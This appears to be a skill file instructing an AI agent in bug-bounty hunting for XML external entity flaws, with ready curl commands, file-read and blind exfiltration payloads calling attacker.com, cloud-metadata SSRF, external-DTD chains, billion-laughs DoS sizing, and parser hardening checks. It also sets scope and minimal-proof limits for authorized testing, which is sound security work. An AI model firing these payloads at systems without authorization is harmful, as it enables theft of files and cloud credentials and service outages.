---
name: hunt-xxe
description: XXE — file read, SSRF, blind XXE via OOB, billion laughs DoS, SOAP/REST XML. Must demonstrate file read or SSRF.
---

# XXE HUNTING — 3 BULLETS MAX

**Core:** XML parser processes external entities = file read / SSRF / DoS.

## DETECTION
```bash
# Basic XXE
curl -s -X POST "https://target.com/api/xml" -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>'
# If /etc/passwd in response → XXE CONFIRMED
# Blind XXE (OOB)
curl -s -X POST "https://target.com/api/xml" -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/steal?data=file:///etc/passwd">]><data>&xxe;</data>'
```

## PAYLOADS
```
File read: <!ENTITY xxe SYSTEM "file:///etc/passwd">
SSRF: <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
Blind: <!ENTITY xxe SYSTEM "http://attacker.com/?data=file:///etc/passwd">
Billion laughs: <!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">
Parameter entity: <!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">%xxe;]>
SOAP: inject XXE in SOAP body
SVG: <svg xmlns="http://www.w3.org/2000/svg"><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><text>&xxe;</text></svg>
```

## CHAINS
```
XXE → file read → secrets → infrastructure access → Critical
XXE → SSRF → cloud metadata → RCE → Critical
XXE → billion laughs DoS → High
```

## PARSER INVENTORY — FIND EVERY XML SURFACE

XXE hides wherever XML is parsed, and most targets parse it in more places than the obvious `/api/xml`:

- **Uploads:** SVG images, DOCX/XLSX/PPTX (OOXML is zipped XML — `word/document.xml`, `xl/workbook.xml`), EPUB, ODF, KML/GPX route imports, RSS/OPML feed import, avatar SVG.
- **Protocols:** SOAP endpoints (including "legacy" ones behind REST front ends), XML-RPC (`/xmlrpc.php`, `/RPC2`), SAML SSO responses/assertions, WebDAV bodies, XMPP stanzas.
- **APIs in disguise:** endpoints that accept JSON but also honour `Content-Type: application/xml` or `text/xml` — replay a JSON request as equivalent XML before concluding "no XML here." Old parsers also wake up on `application/*+xml`.
- **Pipelines:** invoice/order imports (UBL, cXML), config-file upload, plist files, Android manifest/resManifest processing, CI config parsers, log ingestion that parses XML events.
- **Second-order:** the XML is stored and parsed later by a different, weaker parser (reporting engine, thumbnail renderer, search indexer). A payload that does nothing on upload may fire in the back office.

For each surface, note the parser if you can fingerprint it (error messages name Xerces, libxml2, Woodstox, .NET `XmlReader`, Python `lxml`/`xml.etree`, PHP `simplexml`): payload syntax and hardening behaviour differ per parser, and the report is stronger for naming it.

## WORKFLOW

1. **Baseline first:** submit a well-formed document with a harmless *internal* entity (`<!ENTITY t "TESTMARKER">`) and confirm it expands. Entity expansion working = DTD processing is on; no expansion and no error = likely hardened or DTDs ignored — move on quickly.
2. **External probe:** swap in an external entity pointing at your OOB listener with a unique token per surface — the built-in `oob` tool (`action=start` → `callback_url` + label → `action=poll`; `response_body` serves the external DTD for blind exfiltration), provided the target can route back to this host. A DNS/HTTP callback proves external resolution even when nothing reflects.
3. **Classify:** reflected (file content in response), stored, error-based, or blind-OOB only. This decides the extraction channel below.
4. **Extract minimally:** one small, non-sensitive file or a single line as proof (`/etc/hostname`, first line of `/etc/passwd`). Full credential files are rarely needed and often against policy.
5. **Test the sibling surfaces** with the working payload shape — the same parser config usually repeats across the upload, SOAP, and import paths.

## THE FOLLOW-THROUGH LADDER — A WRITTEN PAYLOAD IS A COMMITMENT

XXE hunts die in a specific way: the payload gets written to a file,
the run moves on to something else, and the payload is never fired.
A payload on disk is not a test. Walk the rungs in order, and do not
leave a rung half-climbed:

1. **Fire it.** Every payload you write gets sent to its surface in
   the same work block that produced it. If firing is blocked
   (surface gone, scope question, tool failure), record the blocker
   against the surface in the coverage ledger — "payload written,
   never sent" with no reason is a process failure, not a result.
2. **Classify the channel** from the response (workflow step 3):
   reflected, error-based, blind-OOB, or dead. "Dead" requires the
   internal-entity baseline to have failed too — a dead *external*
   entity with a live internal one is a channel problem, not a
   negative.
3. **Escalate along the channel you have.** Reflected → minimal file
   read. Error-based → error-channel extraction of one line.
   Blind-OOB → external-DTD chain for one line. Each step proves the
   next is possible before attempting it; do not jump from "DOCTYPE
   accepted" to a metadata URL.
4. **Prove the minimum, then stop** (workflow step 4): one line, one
   hostname, one config value. The ladder ends at proof, and the
   proof requirement is a *response or callback you can cite* — a
   payload that "should have worked" is a candidate, labelled as
   such, never a finding.
5. **Sweep the siblings** with the proven shape (workflow step 5)
   before reporting: the same parser configuration usually guards
   every XML surface, and a one-surface report understates a
   parser-wide flaw.

## PARAMETER ENTITIES AND BLIND EXFILTRATION

When general entities are blocked or nothing reflects, parameter entities (`%`) are the workhorse — they are evaluated inside the DTD, before most filters look:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://OOB/?d=%file;'>">
  % eval;
]>
<r>&exfil;</r>
```

- **External DTD is the reliable form:** many parsers refuse to define entities inside entities in the *internal* subset but happily do it from an external DTD you host:
  ```xml
  <!DOCTYPE r [<!ENTITY % dtd SYSTEM "http://OOB/evil.dtd"> % dtd;]>
  ```
  with `evil.dtd` carrying the `% file` / `% eval` / `% exfil` chain above.
- **Exfil channel limits:** file content goes out in a URL — newlines and special characters break it. Single-line files work raw; multi-line content needs the parser to error or a filter-friendly file. Expect to extract `/etc/hostname`, a config value, or one line — plan the proof around that.
- **Local-DTD trick (no outbound needed for the DTD itself):** many systems ship reusable DTDs on disk (Java, DocBook, `/usr/share/xml/...`). Redefining a parameter entity from a local DTD lets you build the exfil chain even when the internal subset is restricted — worth trying when external DTD fetch is blocked but OOB HTTP from entities works.

## ERROR-BASED EXTRACTION

If the parser returns verbose errors, skip OOB exfil entirely:

- Point the entity at a nonexistent path built from the file content — e.g. `file:///nonexistent/%file;` style constructions via parameter entities — and the "file not found" error echoes the content back in the response.
- Fingerprint first: Xerces and libxml2 leak paths/content in errors; .NET and hardened parsers return generic messages (then OOB is your only channel).
- Also probe **XInclude** (`<xi:include parse="text" href="file:///etc/hostname"/>`) and **XML Schema imports** (`xsi:schemaLocation`) — separate code paths, sometimes left enabled when DTDs are disabled, and frequently missed by "XXE fixed" patches that only set one parser flag.

## SVG, DOCX, AND SAML — SURFACE NOTES

- **SVG:** upload as an avatar/image; the entity fires when the image is *rendered or thumbnailed*, often server-side by ImageMagick/rsvg/Batik — check the rendered output and OOB, not the upload response. SVG also carries `<image href>` and CSS `@import` as non-DTD SSRF vectors if entities are dead.
- **DOCX/XLSX:** unzip a valid file, inject the DOCTYPE into `word/document.xml` (or `[Content_Types].xml` in some parsers), rezip preserving structure. The parser that matters may be the preview/conversion service, not the upload handler.
- **SAML:** an XXE in the assertion parser is pre-auth by design — high value, but test only on programs that list SSO in scope, and prove with OOB/file-read on the IdP-facing endpoint, never by tampering with a real login assertion beyond the agreed test account.

## EXPANSION DoS — MEASURE THE PARSER, THEN SIZE THE PAYLOAD

Entity-expansion DoS (billion laughs / quadratic blowup) is the
**weakest and riskiest** XXE demonstration on a production program:
many classify pure DoS as low/informational or explicitly out of
scope. Check policy *before* testing, and on production the bounded
proof below (rungs 1–2 only, then stop) is the whole test — report
expansion as a hardening note attached to the real XXE finding.

Where DoS *is* the objective — a lab/CTF target, or a program that
explicitly scopes availability testing — an untuned payload is why
this class false-negatives: the parser's amplification cap kills a
payload sized by folklore before it crosses the target's
execution-time limit, and the hunt records "didn't work". Tune it:

1. **Baseline.** Time a benign document of similar size through the
   same surface (median of 3). Every later number is relative to
   this; a slow surface proves nothing by itself.
2. **Graduated expansion.** Fire a ladder of nested-entity payloads
   at increasing expansion factors (roughly ×10 per rung: 10³, 10⁴,
   10⁵, 10⁶ expanded bytes), timing each. You are building the
   parser's time-vs-expansion curve, and each rung is small enough
   to be harmless if the curve is steeper than expected. Stop
   climbing the moment a rung errors, truncates, or returns
   materially less than it should have expanded.
3. **Find the amplification cap.** The rung where expansion stops
   growing (parser error, entity limit, truncated output) is the
   cap — parsers differ (libxml2's amplification limits, .NET's
   quotas, Java's JDK limits are all different numbers). Record the
   measured cap; it, not the payload you wish worked, bounds the
   class on this surface.
4. **Size to the limit, under the cap.** From the curve in rung 2,
   compute the expansion that crosses the target's execution-time
   limit (the app's request timeout, gateway timeout, or the
   challenge's stated threshold). If that size exceeds the cap from
   rung 3, the class is *dead at this surface* — record the cap and
   the required size side by side; that pair is the negative's
   evidence, and no payload folklore reopens it.
5. **One confirming shot.** Fire exactly one payload at the
   computed size. Proof is the measured response: timeout, 503, or
   response time over the limit, against the rung-1 baseline. Do
   not repeat it to be sure, and do not climb past it — the
   measurement was the finding.

The same tuning applies to YAML anchor expansion (`&a` / `*a`
nesting) on deserialization surfaces — see `hunt-deserialization`;
the parser and its cap differ, the measure-then-size discipline
is identical.

## PARSER HARDENING CHECKS (WHAT "FIXED" LOOKS LIKE)

Useful for verification and retest reports — a parser is only hardened when *all* of these hold:

- DOCTYPE declarations rejected or DTD processing disabled (`disallow-doctype-decl` / `XMLConstants.FEATURE_SECURE_PROCESSING` with external access restricted in Java; `resolve_entities=False` / defusedxml in Python; `LIBXML_NONET` + no `LIBXML_NOENT` in libxml2; `DtdProcessing.Prohibit` or `XmlResolver = null` in .NET).
- External general entities **and** parameter entities both inert (test both — partial fixes that block `<!ENTITY xxe SYSTEM ...>` but leave `%` external DTD loading are common).
- XInclude and schema-location fetching disabled, not just DTDs.
- Upload pipelines (SVG/OOXML) parse with the same hardened settings as the API — retest every surface from the inventory, not just the one you reported.

## FALSE-POSITIVE TRAPS

- **Callback from a scanner or the CMS itself:** feed/preview features fetch remote DTDs for legitimate reasons; correlate your unique token and timing before claiming.
- **Entity defined but never resolved:** some parsers accept the DOCTYPE, expand internal entities, and silently drop external ones — expansion of `&xxe;` to empty is *not* file read. Require content or OOB proof.
- **WAF-shaped success:** a 200 with your payload reflected in an error page is the WAF echoing input, not the parser processing it.
- **`/etc/passwd` blocked ≠ not vulnerable:** content filters on the response may strip known file bodies while other files (`/etc/hostname`, app config) read fine — try a neutral file before downgrading.

## ESCALATION PATHS

- File read → app config/source → DB creds or signing keys → authenticated compromise (state each hop you actually proved).
- XXE-SSRF → cloud metadata (see `hunt-ssrf-advanced`) → instance credentials.
- Pre-auth SAML/SOAP XXE → internal file read on the identity-facing service — severity rides on the surface, not just the payload.
- Blind OOB only → error-based channel → targeted one-line extraction; if no channel exists, report as blind XXE with the callback evidence and let impact be argued from parser position.

## REPORTING CHECKLIST

- [ ] Exact surface (endpoint/upload/protocol) and parser fingerprint, if known
- [ ] Baseline proof DTD processing is enabled (internal entity expansion)
- [ ] Working payload verbatim, with the channel used: reflected / error-based / blind OOB
- [ ] Minimal extraction proof (one line / hostname) — no bulk file dumps
- [ ] For blind: OOB logs with unique token, timestamps, source IP correlated to the request
- [ ] Sibling surfaces tested with the same payload shape, results listed
- [ ] DoS, if mentioned at all, bounded and policy-checked — never the headline
- [ ] Retest criteria: all four hardening checks above, per surface
